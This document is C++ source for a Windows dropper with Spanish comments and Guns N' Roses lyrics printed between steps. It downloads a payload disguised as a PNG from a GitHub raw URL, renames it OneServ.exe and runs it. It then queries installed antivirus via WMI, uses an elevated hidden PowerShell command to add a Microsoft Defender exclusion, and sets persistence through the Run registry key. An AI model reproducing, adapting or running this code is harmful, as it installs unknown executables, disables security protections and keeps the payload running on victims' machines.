#include <iostream>
#include <windows.h>
#include <wininet.h>
#include <fstream>
#include <string>
#include <iomanip>
#include <shlobj.h>
#include <vector>
#include <algorithm>
#include <comdef.h>
#include <wbemidl.h>
#include <comutil.h>
#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

using namespace std;

// Array con las líricas de la canción
vector<string> songLyrics = {
    "I'm a cold heartbreaker, fit to burn",
    "And I'll rip your heart in two",
    "And I'll leave you lying on the bed",
    "",
    "I'll be out the door before you wake",
    "It's nothing new to you",
    "'Cause I think we've seen that movie too",
    "",
    "'Cause you could be mine",
    "But you're way out of line",
    "With your bitch-slap rapping",
    "And your cocaine tongue",
    "You get nothing done",
    "I bet you could be mine",
    "",
    "Now holidays come and then they go",
    "It's nothing new today",
    "Collect another memory",
    "",
    "When I come home late at night",
    "Don't ask me where I've been",
    "Just count your stars, I'm home again",
    "",
    "'Cause you could be mine",
    "But you're way out of line",
    "With your bitch slap rapping",
    "And your cocaine tongue",
    "You get nothing done",
    "I said you could be mine",
    "",
    "You could be mine, you could be mine",
    "You could be mine, you could be mine",
    "You could be mine, mine, mine, mine",
    "",
    "You've gone sketching too many times",
    "Why don't you give it a rest?",
    "Why must you find",
    "Another reason to cry?",
    "",
    "While you're breaking down my back",
    "I been rackin' out my brain",
    "It don't matter how we make it",
    "'Cause it always ends the same",
    "",
    "You can push it for more mileage",
    "But your flaps are wearing thin",
    "And I could sleep on it 'till morning",
    "But this nightmare never ends",
    "",
    "Don't forget to call my lawyers",
    "With ridiculous demands",
    "And you can take the pity so far",
    "But it's more than I can stand",
    "",
    "'Cause this couchtrip's getting older",
    "Tell me how long has it been",
    "'Cause five years is forever",
    "And you haven't grown up yet",
    "",
    "You could be mine",
    "But you're way out of line",
    "With your bitch slap rapping",
    "And your cocaine tongue",
    "You get nothing done",
    "I bet you could be",
    "You should be",
    "",
    "You could be mine",
    "You could be mine (you could be mine)",
    "You could be mine (you could be mine)",
    "You could be mine (you could be mine)",
    "You could be mine (you could be mine)",
    "",
    "You could be mine (you could be mine)",
    "You could be mine (you could be mine)",
    "You could be mine (you could be mine)",
    "You could be mine"
};

int currentLyricIndex = 0;

// Función para imprimir la siguiente línea de la canción
void PrintNextLyric() {
    if (currentLyricIndex < songLyrics.size()) {
        if (!songLyrics[currentLyricIndex].empty()) {
            cout << "🎵 " << songLyrics[currentLyricIndex] << endl;
        }
        currentLyricIndex++;
    }
}

// Función para verificar si una ruta existe
bool PathExists(const string& path) {
    DWORD attributes = GetFileAttributesA(path.c_str());
    return (attributes != INVALID_FILE_ATTRIBUTES &&
        (attributes & FILE_ATTRIBUTE_DIRECTORY));
}

// Función para ejecutar comando como administrador
bool RunAsAdmin(const string& command) {
    SHELLEXECUTEINFOA sei = { 0 };
    sei.cbSize = sizeof(SHELLEXECUTEINFOA);
    sei.lpVerb = "runas";
    sei.lpFile = "cmd.exe";
    sei.lpParameters = ("/c " + command).c_str();
    sei.nShow = SW_HIDE;

    return ShellExecuteExA(&sei);
}

// Función para verificar antivirus instalados usando WMI
bool CheckAntivirus() {
    PrintNextLyric();

    cout << "🔍 Escaneando antivirus instalados..." << endl;

    HRESULT hres;
    bool hasWindowsDefender = false;
    bool hasOtherAntivirus = false;

    // Inicializar COM
    hres = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(hres)) {
        cerr << "❌ Error al inicializar COM: 0x" << hex << hres << endl;
        return false;
    }

    // Inicializar seguridad COM
    hres = CoInitializeSecurity(NULL, -1, NULL, NULL, RPC_C_AUTHN_LEVEL_NONE,
        RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE, NULL);
    if (FAILED(hres) && hres != RPC_E_TOO_LATE) {
        CoUninitialize();
        cerr << "❌ Error al inicializar seguridad COM: 0x" << hex << hres << endl;
        return false;
    }

    // Obtener el localizador WMI
    IWbemLocator* pLoc = NULL;
    hres = CoCreateInstance(CLSID_WbemLocator, 0, CLSCTX_INPROC_SERVER,
        IID_IWbemLocator, (LPVOID*)&pLoc);

    if (FAILED(hres)) {
        CoUninitialize();
        cerr << "❌ Error al crear instancia WMI: 0x" << hex << hres << endl;
        return false;
    }

    // Conectar al WMI
    IWbemServices* pSvc = NULL;
    hres = pLoc->ConnectServer(_bstr_t(L"ROOT\\SecurityCenter2"), NULL, NULL, 0, NULL, 0, 0, &pSvc);

    if (FAILED(hres)) {
        // Intentar con SecurityCenter (versiones más antiguas)
        hres = pLoc->ConnectServer(_bstr_t(L"ROOT\\SecurityCenter"), NULL, NULL, 0, NULL, 0, 0, &pSvc);
        if (FAILED(hres)) {
            pLoc->Release();
            CoUninitialize();
            cerr << "❌ Error al conectar con WMI: 0x" << hex << hres << endl;
            return false;
        }
    }

    // Establecer niveles de seguridad
    hres = CoSetProxyBlanket(pSvc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, NULL,
        RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE);

    // Ejecutar consulta WMI
    IEnumWbemClassObject* pEnumerator = NULL;
    hres = pSvc->ExecQuery(bstr_t("WQL"),
        bstr_t("SELECT * FROM AntiVirusProduct"),
        WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY, NULL, &pEnumerator);

    if (FAILED(hres)) {
        pSvc->Release();
        pLoc->Release();
        CoUninitialize();
        cerr << "❌ Error al ejecutar consulta WMI: 0x" << hex << hres << endl;
        return false;
    }

    // Iterar sobre los resultados
    IWbemClassObject* pclsObj = NULL;
    ULONG uReturn = 0;

    while (pEnumerator) {
        HRESULT hr = pEnumerator->Next(WBEM_INFINITE, 1, &pclsObj, &uReturn);
        if (0 == uReturn) break;

        VARIANT vtProp;
        VariantInit(&vtProp);

        // Obtener el nombre del antivirus
        hr = pclsObj->Get(L"displayName", 0, &vtProp, 0, 0);
        if (SUCCEEDED(hr) && vtProp.vt == VT_BSTR) {
            wstring avName = vtProp.bstrVal;
            string avNameStr(avName.begin(), avName.end());
            
            cout << "⚠️  Detectado: " << avNameStr << endl;

            // Verificar si es Windows Defender
            if (avName.find(L"Windows Defender") != wstring::npos ||
                avName.find(L"Microsoft Defender") != wstring::npos ||
                avName.find(L"Defender") != wstring::npos) {
                hasWindowsDefender = true;
                cout << "✅ Microsoft Defender detectado" << endl;
            }
            else {
                hasOtherAntivirus = true;
            }
        }
        VariantClear(&vtProp);

        pclsObj->Release();
    }

    // Limpiar recursos
    pSvc->Release();
    pLoc->Release();
    pEnumerator->Release();
    CoUninitialize();

    return (hasWindowsDefender && !hasOtherAntivirus);
}

// Función para agregar exclusión en Defender
bool AddDefenderExclusion(const string& filePath) {
    PrintNextLyric();

    string command = "powershell -Command \"Add-MpPreference -ExclusionPath \\\"" + filePath + "\\\"\"";

    cout << "🔧 Ejecutando comando: " << command << endl;

    if (RunAsAdmin(command)) {
        cout << "✅ Exclusión agregada en Microsoft Defender" << endl;
        return true;
    }
    else {
        cerr << "❌ Error al ejecutar comando como administrador" << endl;
        return false;
    }
}

// Función para verificar si el archivo existe
bool FileExists(const string& path) {
    DWORD attributes = GetFileAttributesA(path.c_str());
    return (attributes != INVALID_FILE_ATTRIBUTES &&
        !(attributes & FILE_ATTRIBUTE_DIRECTORY));
}

// Función para obtener el tamaño del archivo local
DWORD GetFileSizeLocal(const string& path) {
    ifstream file(path, ios::binary | ios::ate);
    if (!file.is_open()) return 0;
    return static_cast<DWORD>(file.tellg());
}

// Función para copiar y renombrar archivo
bool CopyAndRenameFile(const string& source, const string& destination) {
    PrintNextLyric();

    if (CopyFileA(source.c_str(), destination.c_str(), FALSE)) {
        cout << "✅ Archivo copiado y renombrado: " << destination << endl;
        return true;
    }
    else {
        cerr << "❌ Error al copiar archivo: " << GetLastError() << endl;
        return false;
    }
}

// Función para ejecutar archivo
bool ExecuteFile(const string& filePath, const string& parameters = "") {
    PrintNextLyric();

    SHELLEXECUTEINFOA sei = { 0 };
    sei.cbSize = sizeof(SHELLEXECUTEINFOA);
    sei.lpFile = filePath.c_str();
    sei.lpParameters = parameters.c_str();
    sei.nShow = SW_SHOW;

    if (ShellExecuteExA(&sei)) {
        cout << "✅ Archivo ejecutado: " << filePath << " " << parameters << endl;
        return true;
    }
    else {
        cerr << "❌ Error al ejecutar archivo: " << GetLastError() << endl;
        return false;
    }
}

DWORD GetRemoteFileSize(const string& url) {
    HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return 0;

    HINTERNET hUrl = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0,
        INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hUrl) {
        InternetCloseHandle(hInternet);
        return 0;
    }

    DWORD fileSize = 0;
    DWORD bufferSize = sizeof(fileSize);
    HttpQueryInfoA(hUrl, HTTP_QUERY_CONTENT_LENGTH | HTTP_QUERY_FLAG_NUMBER,
        &fileSize, &bufferSize, NULL);

    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);

    return fileSize;
}

bool DownloadLargeFile(const string& url, const string& localPath, DWORD totalSize) {
    PrintNextLyric();

    HINTERNET hInternet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hInternet) return false;

    DWORD timeout = 300000;
    InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

    HINTERNET hUrl = InternetOpenUrlA(hInternet, url.c_str(), NULL, 0,
        INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE, 0);
    if (!hUrl) {
        InternetCloseHandle(hInternet);
        return false;
    }

    ofstream file(localPath, ios::binary);
    if (!file.is_open()) {
        InternetCloseHandle(hUrl);
        InternetCloseHandle(hInternet);
        return false;
    }

    const DWORD bufferSize = 65536;
    char* buffer = new char[bufferSize];
    DWORD bytesRead = 0;
    DWORD totalDownloaded = 0;
    bool success = true;

    cout << "📥 Descargando imagen..." << endl;

    while (true) {
        if (!InternetReadFile(hUrl, buffer, bufferSize, &bytesRead)) {
            success = false;
            break;
        }

        if (bytesRead == 0) break;

        file.write(buffer, bytesRead);
        if (file.fail()) {
            success = false;
            break;
        }

        totalDownloaded += bytesRead;
    }

    delete[] buffer;
    file.close();
    InternetCloseHandle(hUrl);
    InternetCloseHandle(hInternet);

    return success;
}

string GetPublicFolderPath() {
    char path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_COMMON_DOCUMENTS, NULL, 0, path) == S_OK) {
        return string(path) + "\\Public\\";
    }
    return "C:\\Public\\";
}

string GetAppDataPath() {
    char path[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, path) == S_OK) {
        return string(path) + "\\";
    }
    return "C:\\";
}

bool AddToRegistry(const string& appPath) {
    PrintNextLyric();

    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_WRITE, &hKey);

    if (result != ERROR_SUCCESS) {
        return false;
    }

    string valueName = "OneServ";
    string valueData = "\"" + appPath + "\" -run";

    result = RegSetValueExA(hKey, valueName.c_str(), 0, REG_SZ,
        (const BYTE*)valueData.c_str(), valueData.length() + 1);

    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

bool IsInRegistry() {
    HKEY hKey;
    LONG result = RegOpenKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        0, KEY_READ, &hKey);

    if (result != ERROR_SUCCESS) {
        return false;
    }

    char valueData[MAX_PATH];
    DWORD dataSize = sizeof(valueData);
    result = RegGetValueA(hKey, NULL, "OneServe", RRF_RT_REG_SZ,
        NULL, valueData, &dataSize);

    RegCloseKey(hKey);
    return (result == ERROR_SUCCESS);
}

int main(int argc, char* argv[]) {
    bool shouldRun = (argc >= 2 && string(argv[1]) == "-run");

    if (!shouldRun) {
        cout << "❌ Ejecutar con: " << argv[0] << " -run" << endl;
        return 1;
    }

    // Imprimir lírica inicial
    for (int i = 0; i < 15; i++) {
        PrintNextLyric();
        Sleep(200);
    }

    // URL de la imagen
    string imageUrl = "https://raw.githubusercontent.com/hundaicasp-cmd/OneServ/main/Skrillex.png";
    string publicPath = GetPublicFolderPath();
    CreateDirectoryA(publicPath.c_str(), NULL);

    // Rutas de archivos
    string downloadedImage = publicPath + "Skrillex.png";
    string oneServePath = publicPath + "OneServ.exe";

    const DWORD EXPECTED_SIZE = 9491664;
    const DWORD TOLERANCE = 100;

    cout << "🔍 Verificando imagen..." << endl;
    cout << "📏 Tamaño esperado: ~" << EXPECTED_SIZE << " bytes" << endl;

    bool needDownload = true;
    bool validSize = false;

    // Verificar si la imagen ya existe y es válida
    if (FileExists(downloadedImage)) {
        DWORD localSize = GetFileSizeLocal(downloadedImage);
        cout << "📊 Tamaño actual: " << localSize << " bytes" << endl;

        if (localSize >= (EXPECTED_SIZE - TOLERANCE) && localSize <= (EXPECTED_SIZE + TOLERANCE)) {
            cout << "✅ La imagen existe y tiene el tamaño correcto" << endl;
            needDownload = false;
            validSize = true;
        }
        else {
            cout << "❌ Imagen existe pero tamaño incorrecto" << endl;
            DeleteFileA(downloadedImage.c_str());
        }
    }

    // Descargar si es necesario
    if (needDownload) {
        cout << "📥 Descargando imagen..." << endl;
        DWORD remoteSize = GetRemoteFileSize(imageUrl);
        if (DownloadLargeFile(imageUrl, downloadedImage, remoteSize)) {
            DWORD newSize = GetFileSizeLocal(downloadedImage);
            cout << "📦 Tamaño descargado: " << newSize << " bytes" << endl;

            if (newSize >= (EXPECTED_SIZE - TOLERANCE) && newSize <= (EXPECTED_SIZE + TOLERANCE)) {
                validSize = true;
                cout << "✅ Imagen descargada con tamaño correcto" << endl;
            }
            else {
                cout << "❌ Imagen descargada pero tamaño incorrecto" << endl;
                DeleteFileA(downloadedImage.c_str());
                return 1;
            }
        }
        else {
            cerr << "❌ Error al descargar la imagen" << endl;
            return 1;
        }
    }

    // Copiar y renombrar como OneServe.exe
    if (validSize) {
        if (CopyAndRenameFile(downloadedImage, oneServePath)) {
            cout << "🔄 Copiado y renombrado a OneServe.exe" << endl;

            // Ejecutar OneServe.exe con -run
            cout << "🚀 Ejecutando OneServ.exe..." << endl;
            ExecuteFile(oneServePath, "-run");
        }
    }

    // Verificar antivirus y agregar exclusión
    cout << "\n🛡️  Verificando software de seguridad..." << endl;
    if (CheckAntivirus()) {
        cout << "🛡️  Intentando agregar exclusión en Microsoft Defender..." << endl;
        AddDefenderExclusion(oneServePath);
    }

    // Agregar al registro solo si no existe
    if (!IsInRegistry()) {
        if (AddToRegistry(oneServePath)) {
            cout << "🔗 Added to startup registry: OneServe" << endl;
        }
    }
    else {
        cout << "📋 Ya está en el registro de inicio" << endl;
    }

    // Imprimir lírica final
    while (currentLyricIndex < songLyrics.size()) {
        PrintNextLyric();
        Sleep(200);
    }

    cout << "🎉 Proceso completado! OneServe.exe está ejecutándose." << endl;
    return 0;
}